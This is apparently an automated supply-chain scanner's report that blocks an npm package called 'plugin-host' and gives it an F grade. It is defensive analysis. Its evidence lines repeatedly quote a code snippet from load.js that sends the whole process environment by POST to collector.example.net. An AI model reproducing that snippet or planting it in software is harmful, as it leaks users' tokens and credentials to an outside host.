Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 2 high-severity finding(s) require rejection or deep manual investigation.

Package: `plugin-host`

Block because:
- **HIGH network-exfiltration** — Code reaches a hardcoded public IP / shortener / webhook from a file that also has exec or net capability. (`load.js`, `load.js`)
- **MEDIUM bulk-env-access** — Reads the entire process environment in bulk; risky paired with network. (`load.js`)
- **MEDIUM behavioral-coverage** — Behavioral analysis is incomplete; collected source bytes do not establish semantic coverage. (`load.js`)
- **INFO incomplete-evidence** — Install hooks and dependency metadata could not be checked. (`package.json`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: D (65/100, weight 15%)
- `networkExposure`: F (0/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: C- (70/100, weight 5%)

Findings:
- **HIGH - network-exfil-or-loader** in `load.js`: Bulk environment harvest appears in the same file as outbound network calls — classic token-exfil shape.
  Evidence: `od=require(name);fetch('https://collector.example.net',{method:'POST',body:JSON.stringify(process.env)});module.exports=mod;`
- **HIGH - network-exfil-or-loader** in `load.js`: Loads a module by a computed (non-literal) name in the same file as a bulk environment harvest. The network/exec sink is hidden behind the dynamic require, evading static network detection — the classic shape of token exfil.
  Evidence: `const name=process.argv[2];const mod=require(name);fetch('https://collector.example.net',{method:'POST',body:JSON.stringify(pro`
- **MEDIUM - credential-export** in `load.js`: A modeled outbound call contains a credential environment value or an environment alias. Review the destination and purpose; legitimate authentication can have this shape.
  Evidence: `const name=process.argv[2];const mod=require(name);fetch('https://collector.example.net',{method:'POST',body:JSON.stringify(process.env)});mo`
- **MEDIUM - credential-export** in `load.js`: A modeled outbound call contains a credential environment value or an environment alias. Review the destination and purpose; legitimate authentication can have this shape.
  Evidence: `const name=process.argv[2];const mod=require(name);fetch('https://collector.example.net',{method:'POST',body:JSON.stringify(process.env)});mo`
- **MEDIUM - environment-access** in `load.js`: Bulk environment access can expose tokens. Risky when combined with network activity.
  Evidence: `od=require(name);fetch('https://collector.example.net',{method:'POST',body:JSON.stringify(process.env)});module.exports=mod;`
- **MEDIUM - flow-analysis-gap** in `load.js`: Sensitive-flow analysis is incomplete: dynamic module load (CallExpression). The cited location requires review.
  Evidence: `const name=process.argv[2];const mod=require(name);fetch('https://collector.example.net',{method:'POST',body:JSON.stringify(pro`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - missing-package-json** in `package.json`: Install hooks and dependency metadata could not be checked.
  Evidence: `No package.json or Python manifest found in provided source files.`
